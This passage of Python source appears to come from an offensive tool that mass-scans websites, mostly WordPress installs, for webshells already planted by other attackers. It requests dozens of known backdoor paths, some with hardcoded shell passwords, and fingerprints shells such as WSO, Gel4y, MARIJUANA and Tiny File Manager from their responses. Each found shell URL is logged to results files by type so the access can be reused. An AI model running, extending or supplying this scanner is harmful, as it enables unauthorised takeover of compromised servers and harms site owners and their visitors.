        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/site/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282\n')
            
        check = requests.get(url_http + '/wp-includes/js/tinymce/plugins/compat3x/css/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '-rw-r--r--' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-includes/js/tinymce/plugins/compat3x/css/index.php\n')

        check = requests.get(url_http + '/wp-admin/images/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-admin/images/index.php\n')

        check = requests.get(url_http + '/oxi-rex.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/oxi-rex.php\n')

        check = requests.get(url_http + '/wp-content/themes/twenty/twenty.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/themes/twenty/twenty.php\n')

        check = requests.get(url_http + '/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/updates.php\n')

        check = requests.get(url_http + '/libraries/legacy/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/libraries/legacy/updates.php\n')

        check = requests.get(url_http + '/libraries/phpmailer/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/libraries/phpmailer/updates.php\n')

        check = requests.get(url_http + '/libraries/vendor/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/libraries/vendor/updates.php\n')

        check = requests.get(url_http + '/ok.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/ok.php\n')

        check = requests.get(url_http + '/ccx/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/ccx/index.php\n')
      
    except Exception as e:
        failed(url_http)
            
def checkkrocosebelas(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-2019.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '[+] MINI SH3LL' in check.text or 'Gel4y' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-2019.php\n')

        check = requests.get(url_http + '/class-IXR-date.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/class-IXR-date.php\n')

        check = requests.get(url_http + '/configNRB/admin.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(site + '/configNRB/admin.php\n')
  
        check = requests.get(url_http + '/dropdown.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/dropdown.php\n')

        check = requests.get(url_http + '/wp-content/dropdown.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/dropdown.php\n')

        check = requests.get(url_http + '/wp-includes/dropdown.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/dropdown.php\n')

        check = requests.get(url_http + '/wp-content/updraft/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesabout(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-content/updraft/about.php\n')

    except Exception as e:
        failed(url_http)
  
def checkkrocoduabelas(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)
        
        check = requests.get(url_http + '/wp-content/upgrade-temp-backup/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-content/upgrade-temp-backup/about.php\n')

        check = requests.get(url_http + '/wp-content/banners/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-content/banners/about.php\n')

        check = requests.get(url_http + '/wp-includes/IXR/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/IXR/about.php\n')

        check = requests.get(url_http + '/wp-atom.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '{Ninja-Shell}' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [Ninja]'.format(url, fg))
            open('results/atom.txt', 'a').write(url_http + '/wp-atom.php\n')

        check = requests.get(url_http + '/fw.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/fw.php\n')

        check = requests.get(url_http + '/lock.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/lock.php\n')

        check = requests.get(url_http + '/wp-content/product.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/blablabla\n')

        check = requests.get(url_http + '/wp-content/index.php?x=ooo', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'Uname:' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-content/index.php?x=ooo\n')

        check = requests.get(url_http + '/0x1949.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'" in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/0x1949.php\n')

        check = requests.get(url_http + '/wp-login.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.content:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url + '/wp-login.php\n')

        check = requests.get(url_http + '/wp-content/plugins/x/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.content:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url + '/wp-content/plugins/x/index.php\n')

        check = requests.get(url_http + '/epinyins.php', headers=headers, allow_redirects=True, verify=False, timeout=15)
        if 'Hunter Neel' in check.content:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url + '/epinyins.php\n')

        check = requests.get(url_http + '/admin.php', headers=headers, allow_redirects=True, timeout=15)
        if 'Hunter Neel' in check.content or '<title>File manager</title>' in check.content or 'Uname:' in check.content or '-= Team Anon Force =-' in check.content:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url + '/admin.php\n')

        check = requests.get(url_http + '/dropdown.php', headers=headers, allow_redirects=True, timeout=15)
        if 'type="button">Upload File<' in check.content:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url + '/dropdown.php\n')

        check = requests.get(url_http + '/wb.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'WIBUHAX0R1337' in check.content:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url + '/wb.php\n')

        check = requests.get(url_http + '/xxc.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.content:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url + '/xxc.php\n')

        check = requests.get(url_http + '/defaults.php?pass=yt9', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<input type="password" name="pwdyt" value placeholder="passwd">' in check.text or '<input type="submit" name="submit" value="submit">' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url + '/defaults.php?pass=yt9\n')

        check = requests.get(url_http + '/wp-hoard.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Gel4y Mini Shell</a>' in check.text or '<title>Gel4y' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url + '/wp-hoard.php\n')

        check = requests.get(url_http + '/wp-content/plugins/dummyyummy/wp-signup.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Simple Shell' in check.text or '<title>Gel4y' in check.text:
            successimple(url_http)
            open('results/simple.txt', 'a').write(url + '/wp-content/plugins/dummyyummy/wp-signup.php\n')

        check = requests.get(url_http + '/wp-content/plugins/pwnd-1/pwnd.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<a href="?">Gel4y Mini Shell</a>' in check.text or 'Mr.Combet' in check.text or 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<form action="" method="post" enctype="multipart/form-data" name="uploader" id="uploader"><input type="file" name="file"><input name="_upl" type="submit" id="_upl" value="Upload"></form>' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/pwnd-1/pwnd.php\n')             
            
    except Exception as e:
        failed(url_http)
 
def checkkrocotigabelas(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-manage0.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'Yanz Webshell!' in check.text:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/wp-manage0.php\n')           

        check = requests.get(url_http + '/outpull.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'Yanz Webshell!' in check.text:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/outpull.php\n')           

        check = requests.get(url_http + '/unsets.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'Yanz Webshell!' in check.text:
            succeswso(url_http)
            open('results/Yanz Webshell!.txt', 'a').write(url_http + '/unsets.php\n')           

        check = requests.get(url_http + '/owl22.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Owl PHPMailer' in check.text:
            succesmailer(url_http)
            open('results/mailer.txt', 'a').write(url_http + '/owl22.php\n')

        check = requests.get(url_http + '/wp-managee1.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-managee1.php\n')
            
        check = requests.get(url_http + '/wp-manage1.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-manage1.php\n')
 
        check = requests.get(url_http + '/cloud.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<h1>Ghost Exploiter Team Official</h1>' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/cloud.php\n')

        check = requests.get(url_http + '/doc.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<h2>Your IP :' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [color]'.format(url_http, fg))
            open('results/color.txt', 'a').write(url_http + '/doc.php\n')
            
        check = requests.get(url_http + '/file.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<input type="submit" name="mkdir" value="Make directory">' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/file.php\n')
            
        check = requests.get(url_http + '/license.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<b>Yanz Webshell!</b>' in check.text or 'Mr.Combet' in check.text or 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>请勿使用非法用途</title>' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succeswso(url_http)
            open('results/random.txt', 'a').write(url_http + '/license.php\n')             

        check = requests.get(url_http + '/mariju.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/mariju.php\n')
 
        check = requests.get(url_http + '/moon.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>Gel4y Mini Shell</title>' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/moon.php\n')

        check = requests.get(url_http + '/sgd.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>Gel4y Mini Shell</title>' in check.text or 'File Upload :' in check.text or '<button type="submit">Submit</button>' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/sgd.php\n')
            
        check = requests.get(url_http + '/webdb.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>Gel4y Mini Shell</title>' in check.text or 'File Upload :' in check.text or '<input type="submit" value="ok">' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/webdb.php\n')
            
        check = requests.get(url_http + '/wp-sigunq.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>Gel4y Mini Shell</title>' in check.text or 'File Upload :' in check.text or '<a href="wp-sigunq.php">Home</a>' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-sigunq.php\n')
            
        check = requests.get(url_http + '/wp-logout.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>Gel4y Mini Shell</title>' in check.text or 'File Upload :' in check.text or '<h1>File manager</h1>' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-logout.php\n')
            
        check = requests.get(url_http + '/wp-hoard.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<a href="?">Gel4y Mini Shell</a>' in check.text or 'Mr.Combet' in check.text or 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>请勿使用非法用途</title>' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [color]'.format(url_http, fg))
            open('results/color.txt', 'a').write(url_http + '/wp-hoard.php\n')             
           
        check = requests.get(url_http + '/wp-blog.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<a href="?">Gel4y Mini Shell</a>' in check.text or 'Mr.Combet' in check.text or 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<title>请勿使用非法用途</title>' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [color]'.format(url_http, fg))
            open('results/color.txt', 'a').write(url_http + '/wp-blog.php\n')             
           
        check = requests.get(url_http + '/wzy.php?action=door123', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<a href="?">Gel4y Mini Shell</a>' in check.text or 'Mr.Combet' in check.text or 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '?action=door123&path=/' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [color]'.format(url_http, fg))
            open('results/color.txt', 'a').write(url_http + '/wzy.php?action=door123\n')             

        check = requests.get(url_http + '/top.php?action=door123', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<a href="?">Gel4y Mini Shell</a>' in check.text or 'Mr.Combet' in check.text or 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '?action=door123&path=/' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [color]'.format(url_http, fg))
            open('results/color.txt', 'a').write(url_http + '/top.php?action=door123\n')             
           
        check = requests.get(url_http + '/wp-content/plugins/WordPressCore/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '-rw-r--r--' in check.text or '<title>#I LOVE YOU EVERDAY#</title>' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/WordPressCore/\n')             
           
        check = requests.get(url_http + '/wp-content/uploads/wpr-addons/forms/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '-rw-r--r--' in check.text or '<title>#I LOVE YOU EVERDAY#</title>' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/uploads/wpr-addons/forms/\n')             
           
        check = requests.get(url_http + '/wp-content/plugins/index.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '-rw-r--r--' in check.text or '<title>#I LOVE YOU EVERDAY#</title>' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/index.php?p=\n')             
           
        check = requests.get(url_http + '/wp-content/plugins/pwnd/pwnd.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<a href="?">Gel4y Mini Shell</a>' in check.text or 'Mr.Combet' in check.text or 'Uname:' in check.text or 'File Manager </a>' in check.text or '<h1>File manager</h1>' in check.text or '<form action="" method="post" enctype="multipart/form-data" name="uploader" id="uploader"><input type="file" name="file"><input name="_upl" type="submit" id="_upl" value="Upload"></form>' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/pwnd/pwnd.php\n')             
    
    except Exception as e:
        failed(url_http)

def checkkrocoempatbelas(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/.tmb/mariju.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/.tmb/mariju.php\n')

        check = requests.get(url_http + '/phpmailer.lang-sv.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/phpmailer.lang-sv.php\n')
            
        check = requests.get(url_http + '/.well-known/acme-challenge/mariju.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/.well-known/acme-challenge/mariju.php\n')
            
        check = requests.get(url_http + '/.well-known/pki-validation/class_api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/.well-known/pki-validation/class_api.php\n')

        check = requests.get(url_http + '/class_api.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '%PDF-0-1<form action="" method="post"><input type="text" name="_rg"><input type="submit" value=">>"' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesclassapi(url_http)
            open('results/class.api.txt', 'a').write(url_http + '/class_api.php\n')

        check = requests.get(url_http + '/wso-x569.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wso-x569.php\n')

        check = requests.get(url_http + '/wp-includes/js/500.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<input name="_upl"id="_upl"type="submit"value="Upload"' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/js/500.php\n')
  
        check = requests.get(url_http + '/wp-includes/SimplePie/plugins.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/SimplePie/plugins.php\n')
 
        check = requests.get(url_http + '/wp-includes/SimplePie/plugins.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/SimplePie/plugins.php\n')
 
        check = requests.get(url_http + '/wp-includes/SimplePie/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/SimplePie/index.php\n')
 
        check = requests.get(url_http + '/wp-includes/SimplePie/file.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/SimplePie/file.php\n')
 
        check = requests.get(url_http + '/wp-includes/SimplePie/file.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/SimplePie/file.php\n')
 
        check = requests.get(url_http + '/wp-includes/sodium_compat/src/Core/Curve25519/Ge/wp_blog.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/sodium_compat/src/Core/Curve25519/Ge/wp_blog.php\n')
 
        check = requests.get(url_http + '/wp-content/themes/tflow/up.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<input type="file" name="files"><input type=submit value="Up"' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/wp-content/themes/tflow/up.php\n')

        check = requests.get(url_http + '/wp-content/themes/wp-pridmag/up.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<input type="file" name="files"><input type=submit value="Up"' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/wp-content/themes/wp-pridmag/up.php\n')
   
        check = requests.get(url_http + '/wp-content/themes/travel/issue.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/themes/travel/issue.php\n')

        check = requests.get(url_http + '/wp-admin/maint/users.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succesusers(url_http)
            open('results/users.txt', 'a').write(url_http + '/wp-admin/maint/users.php\n')

        check = requests.get(url_http + '/wp-admin/css/colors/ectoplasm/users.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succesusers(url_http)
            open('results/users.txt', 'a').write(url_http + '/wp-admin/css/colors/ectoplasm/users.php\n')

        check = requests.get(url_http + '/wp-admin/user/users.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succesusers(url_http)
            open('results/users.txt', 'a').write(url_http + '/wp-admin/user/users.php\n')

        check = requests.get(url_http + '/cgi-bin/users.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succesusers(url_http)
            open('results/users.txt', 'a').write(url_http + '/cgi-bin/users.php\n')

        check = requests.get(url_http + '/wp-admin/images/users.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text or 'drwxr-xr-x' in check.text:
            succesusers(url_http)
            open('results/users.txt', 'a').write(url_http + '/wp-admin/images/users.php\n')
  
    except Exception as e:
        failed(url_http)
                  
def chectiny(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/.well-known/pki-validation/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/.well-known/pki-validation/xmrlpc.php?p=\n')
        else:
            failed(url_http)

        check = requests.get(url_http + '/wp-includes/js/tinymce/skins/lightgray/img/index.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
